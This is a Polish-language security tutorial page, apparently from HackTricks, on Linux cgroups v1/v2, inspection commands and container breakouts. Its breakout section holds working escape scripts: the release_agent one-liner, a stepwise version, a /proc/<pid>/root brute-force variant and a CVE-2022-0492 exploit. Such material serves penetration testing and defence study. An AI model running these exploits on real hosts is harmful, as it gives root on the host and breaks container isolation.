# <span class="translation-source-anchor" id="cgroups"></span>grupy kontrolne

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Grupy kontrolne Linuksa (**control groups** ) to mechanizm jądra służący do grupowania procesów na potrzeby rozliczania, ograniczania, nadawania priorytetów i egzekwowania zasad. O ile przestrzenie nazw dotyczą przede wszystkim izolowania widoku zasobów, o tyle cgroups służą głównie do kontrolowania, **jak dużo** tych zasobów może zużywać grupa procesów oraz — w niektórych przypadkach — **z jakimi klasami zasobów** może ona w ogóle wchodzić w interakcje. Kontenery stale korzystają z cgroups, nawet jeśli użytkownik nigdy nie zagląda do nich bezpośrednio, ponieważ niemal każde nowoczesne środowisko uruchomieniowe musi mieć sposób, by przekazać jądru: „te procesy należą do tego obciążenia i obowiązują je następujące reguły dotyczące zasobów”.

Dlatego silniki kontenerów umieszczają każdy nowy kontener we własnym poddrzewie cgroup. Gdy drzewo procesów już się tam znajdzie, środowisko uruchomieniowe może ograniczyć pamięć, limitować liczbę PID-ów, regulować udział w użyciu procesora, kontrolować operacje wejścia/wyjścia i ograniczać dostęp do urządzeń. W środowisku produkcyjnym ma to zasadnicze znaczenie zarówno dla bezpieczeństwa środowiska wielodostępnego, jak i dla zwykłego porządku operacyjnego. Kontener bez istotnych ograniczeń zasobów może wyczerpać pamięć, zalać system procesami albo zmonopolizować procesor i operacje wejścia/wyjścia, destabilizując w ten sposób hosta lub sąsiednie obciążenia.

Z punktu widzenia bezpieczeństwa cgroups mają znaczenie z dwóch odrębnych powodów. Po pierwsze, nieprawidłowe limity zasobów lub ich brak umożliwiają proste ataki typu odmowa usługi. Po drugie, niektóre funkcje cgroups — zwłaszcza w starszych konfiguracjach **cgroup v1** — historycznie umożliwiały skuteczne ucieczki z kontenera, gdy można było zapisywać w ich ustawieniach z jego wnętrza.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 a v2

W użyciu są dwa główne modele cgroups. **cgroup v1** udostępnia wiele hierarchii kontrolerów, a starsze opisy exploitów często dotyczą osobliwych, niekiedy dających nadmierne uprawnienia reguł, które tam obowiązują. **cgroup v2** wprowadza bardziej ujednoliconą hierarchię i na ogół czytelniejsze działanie. Nowoczesne dystrybucje coraz częściej preferują cgroup v2, ale nadal spotyka się środowiska mieszane lub starsze, dlatego przy analizie rzeczywistych systemów oba modele wciąż mają znaczenie.

Ta różnica jest istotna, ponieważ niektóre z najsłynniejszych przypadków ucieczki z kontenera, takie jak nadużycia **`release_agent`** w cgroup v1, są ściśle związane ze starszym działaniem cgroups. Czytelnik, który natrafi na blogu na exploit dotyczący cgroup, a następnie bezrefleksyjnie zastosuje go w nowoczesnym systemie korzystającym wyłącznie z cgroup v2, prawdopodobnie błędnie oceni, co jest możliwe w danym środowisku.

Informacje o nadużyciach związanych z dołączaniem do przestrzeni nazw cgroup v2 przy użyciu odziedziczonego deskryptora migracji znajdziesz w sekcji [przestrzeń nazw cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Inspekcja

Najszybszy sposób, by sprawdzić, gdzie znajduje się bieżąca powłoka:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Plik `/proc/self/cgroup` pokazuje ścieżki cgroup powiązane z bieżącym procesem. Na nowoczesnym hoście z cgroup v2 często zobaczysz wpis ujednolicony. Na starszych hostach lub hostach hybrydowych możesz zobaczyć wiele ścieżek kontrolerów v1. Gdy znasz już ścieżkę, możesz sprawdzić odpowiednie pliki w `/sys/fs/cgroup`, aby zobaczyć limity i bieżące wykorzystanie zasobów.

Na hoście z cgroup v2 przydatne są następujące polecenia:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Te pliki pokazują, które kontrolery istnieją i które z nich są delegowane do podrzędnych grup cgroup. Ten model delegowania ma znaczenie w środowiskach bez uprawnień roota i zarządzanych przez systemd, gdzie środowisko uruchomieniowe może kontrolować tylko tę część funkcji cgroup, którą faktycznie deleguje hierarchia nadrzędna.

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

Jednym ze sposobów obserwowania cgroups w praktyce jest uruchomienie kontenera z limitem pamięci:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Możesz też wypróbować kontener z limitem PID-ów:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Te przykłady są przydatne, ponieważ pomagają powiązać flagę środowiska uruchomieniowego z interfejsem plików jądra. Środowisko uruchomieniowe nie egzekwuje reguły w magiczny sposób — zapisuje odpowiednie ustawienia cgroup, a następnie jądro egzekwuje je wobec drzewa procesów.

## <span class="translation-source-anchor" id="runtime-usage"></span>Korzystanie ze środowisk uruchomieniowych

Docker, Podman, containerd i CRI-O korzystają z cgroups w ramach normalnego działania. Różnice zwykle nie dotyczą tego, czy używają cgroups, lecz **jakie wartości domyślne wybierają**, **jak współpracują z systemd**, **jak działa delegowanie w trybie bez uprawnień roota** oraz **jaka część konfiguracji jest kontrolowana na poziomie silnika, a jaka na poziomie orkiestracji**.

W Kubernetes żądania zasobów i limity ostatecznie stają się konfiguracją cgroup na węźle. Droga od YAML-a Poda do egzekwowania przez jądro prowadzi przez kubelet, środowisko uruchomieniowe CRI i środowisko uruchomieniowe OCI, ale to cgroups nadal stanowią mechanizm jądra, który ostatecznie stosuje regułę. W środowiskach Incus/LXC cgroups również są szeroko wykorzystywane, zwłaszcza że kontenery systemowe często udostępniają bogatsze drzewo procesów i wiążą się z oczekiwaniami operacyjnymi bardziej zbliżonymi do maszyn wirtualnych.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Błędna konfiguracja i ucieczki z kontenerów

Klasyczny problem bezpieczeństwa związany z cgroups dotyczy zapisywalnego mechanizmu **`release_agent` w cgroup v1** . W tym modelu, jeśli atakujący mógł zapisywać odpowiednie pliki cgroup, włączyć `notify_on_release` i kontrolować ścieżkę zapisaną w `release_agent`, po opróżnieniu cgroup jądro mogło uruchomić wybraną przez niego ścieżkę w początkowych przestrzeniach nazw hosta. Dlatego starsze opracowania poświęcają tak wiele uwagi możliwości zapisu kontrolerów cgroup, opcjom montowania oraz warunkom dotyczącym przestrzeni nazw i możliwości.

Nawet gdy `release_agent` jest niedostępny, błędy konfiguracji cgroup nadal mają znaczenie. Zbyt szeroki dostęp do urządzeń może sprawić, że urządzenia hosta będą dostępne z kontenera. Brak limitów pamięci i PID-ów może zmienić zwykłe wykonanie kodu w atak DoS na hosta. Niewłaściwa delegacja cgroup w scenariuszach bez uprawnień roota może również wprowadzić obrońców w błąd i sprawić, że założą istnienie ograniczenia, którego środowisko uruchomieniowe w rzeczywistości nigdy nie mogło zastosować.

### <span class="translation-source-anchor" id="release_agent-background"></span>Informacje o `release_agent`

Technika `release_agent` dotyczy wyłącznie **cgroup v1**. Podstawowa idea polega na tym, że gdy kończy działanie ostatni proces w cgroup, a ustawienie `notify_on_release=1` jest aktywne, jądro uruchamia program, którego ścieżka jest zapisana w `release_agent`. Uruchomienie odbywa się w **początkowych przestrzeniach nazw hosta**, dzięki czemu zapisywalny `release_agent` staje się prymitywem umożliwiającym ucieczkę z kontenera.

Aby technika zadziałała, atakujący zazwyczaj potrzebuje:

- zapisywalnej hierarchii **cgroup v1**
- możliwości utworzenia lub użycia podrzędnej grupy cgroup
- możliwości ustawienia `notify_on_release`
- możliwości zapisania ścieżki w `release_agent`
- ścieżki, która z punktu widzenia hosta wskazuje plik wykonywalny

### <span class="translation-source-anchor" id="classic-poc"></span>Klasyczny PoC

Historyczny jednolinijkowy PoC wygląda tak:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Ten PoC zapisuje ścieżkę do ładunku w `release_agent`, wyzwala zwolnienie grupy cgroup, a następnie odczytuje plik wyjściowy utworzony na hoście.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Przejrzysty opis krok po kroku

Ten sam pomysł łatwiej zrozumieć, gdy rozłoży się go na kroki.<sup>[[1]](#references)</sup>

1. Utwórz i przygotuj zapisywalną grupę cgroup:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Ustal ścieżkę na hoście odpowiadającą systemowi plików kontenera:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Umieść ładunek dostępny przez ścieżkę hosta:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Wyzwól wykonanie, opróżniając grupę cgroup:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Skutkiem jest wykonanie ładunku po stronie hosta z uprawnieniami administratora hosta (root). W rzeczywistym exploicie ładunek zwykle zapisuje plik potwierdzający, uruchamia powłokę zwrotną lub modyfikuje stan hosta.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Wariant ze ścieżką względną z użyciem `/proc/<pid>/root`

W niektórych środowiskach ścieżka na hoście do systemu plików kontenera nie jest oczywista lub ukrywa ją sterownik pamięci masowej. W takim przypadku ścieżkę do ładunku można podać za pomocą `/proc/<pid>/root/...`, gdzie `<pid>` to PID hosta należący do procesu w bieżącym kontenerze. Na tym opiera się wariant polegający na brute force ze ścieżką względną:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Istotą tej sztuczki nie jest sam brute force, lecz postać ścieżki: `/proc/<pid>/root/...` pozwala jądru rozwiązać ścieżkę do pliku w systemie plików kontenera z przestrzeni nazw hosta, nawet jeśli bezpośrednia ścieżka do jego lokalizacji na hoście nie jest wcześniej znana.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Wariant CVE-2022-0492

W 2022 roku CVE-2022-0492 wykazało, że przy zapisie do `release_agent` w cgroup v1 nie sprawdzano prawidłowo uprawnienia `CAP_SYS_ADMIN` w **początkowej** przestrzeni nazw użytkowników. Dzięki temu technika była znacznie łatwiej dostępna w podatnych jądrach, ponieważ proces w kontenerze, który mógł zamontować hierarchię cgroup, mógł zapisać `release_agent`, nie mając wcześniej uprawnień w przestrzeni nazw użytkowników hosta.<sup>[[3]](#references)</sup>

Minimalny exploit:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Na podatnym jądrze host wykonuje `/proc/self/exe` z uprawnieniami roota hosta.

Aby sprawdzić, czy możliwe jest praktyczne wykorzystanie, zacznij od ustalenia, czy środowisko nadal udostępnia zapisywalne ścieżki cgroup v1 lub niebezpieczny dostęp do urządzeń:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Jeśli `release_agent` istnieje i można do niego zapisywać, masz już do czynienia z warunkami sprzyjającymi przełamaniu zabezpieczeń w starszym środowisku:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Jeśli sama ścieżka cgroup nie pozwala na ucieczkę, kolejnym praktycznym zastosowaniem jest często odmowa usługi lub rekonesans:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Te polecenia szybko pozwalają ustalić, czy obciążenie może uruchomić fork bombę, intensywnie zużywać pamięć albo nadużywać zapisywalnego interfejsu starszego mechanizmu cgroup.

## <span class="translation-source-anchor" id="checks"></span>Kontrole

Podczas analizy celu sprawdzenie cgroup ma na celu ustalenie, który model cgroup jest używany, czy kontener widzi zapisywalne ścieżki kontrolerów oraz czy stare mechanizmy ucieczki, takie jak `release_agent`, w ogóle mają znaczenie.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Na co warto zwrócić uwagę:

- Jeśli `mount | grep cgroup` pokazuje **cgroup v1**, starsze opisy metod ucieczki stają się bardziej istotne.
- Jeśli `release_agent` istnieje i jest dostępny, warto od razu przyjrzeć się temu dokładniej.
- Jeśli widoczna hierarchia cgroup jest zapisywalna, a kontener ma też rozbudowane uprawnienia, środowisko wymaga znacznie dokładniejszej analizy.

Jeśli odkryjesz **cgroup v1**, zapisywalne montowania kontrolerów oraz kontener, który ma też rozbudowane uprawnienia lub słabą ochronę seccomp/AppArmor, takie połączenie wymaga szczególnej uwagi. cgroups są często traktowane jako nudny temat zarządzania zasobami, ale historycznie stanowiły element jednych z najbardziej pouczających łańcuchów ucieczki z kontenera — właśnie dlatego, że granica między „kontrolą zasobów” a „wpływem na hosta” nie zawsze była tak wyraźna, jak zakładano.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Domyślne ustawienia środowiska uruchomieniowego

| Środowisko uruchomieniowe / platforma | Stan domyślny | Domyślne działanie | Typowe ręczne osłabianie zabezpieczeń |
| --- | --- | --- | --- |
| Docker Engine | Domyślnie włączone | Kontenery są automatycznie umieszczane w cgroups; limity zasobów są opcjonalne, o ile nie zostaną ustawione za pomocą flag | pominięcie `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Domyślnie włączone | `--cgroups=enabled` jest ustawieniem domyślnym; domyślna przestrzeń nazw cgroup zależy od wersji cgroup (`private` w cgroup v2, `host` w niektórych konfiguracjach cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, złagodzone ograniczenia dostępu do urządzeń, `--privileged` |
| Kubernetes | Domyślnie włączone przez środowisko wykonawcze | Pody i kontenery są umieszczane w cgroups przez środowisko wykonawcze węzła; szczegółowa kontrola zasobów zależy od ustawień `resources.requests` / `resources.limits` | pominięcie żądań/limitów zasobów, uprzywilejowany dostęp do urządzeń, błędna konfiguracja środowiska wykonawczego na poziomie hosta |
| containerd / CRI-O | Domyślnie włączone | cgroups są częścią standardowego zarządzania cyklem życia | bezpośrednie konfiguracje środowiska wykonawczego, które łagodzą ograniczenia dostępu do urządzeń lub udostępniają zapisywalne interfejsy cgroup v1 starszego typu |

Ważna różnica polega na tym, że **istnienie cgroup** jest zazwyczaj domyślne, natomiast **użyteczne ograniczenia zasobów** są często opcjonalne, o ile nie zostaną jawnie skonfigurowane.



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Zrozumienie ucieczek z kontenerów Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Ucieczka z uprzywilejowanego kontenera — release_agent w grupach kontrolnych](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nowa luka w zabezpieczeniach Linuksa CVE-2022-0492 dotycząca cgroups: czy kontenery mogą się wydostać?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
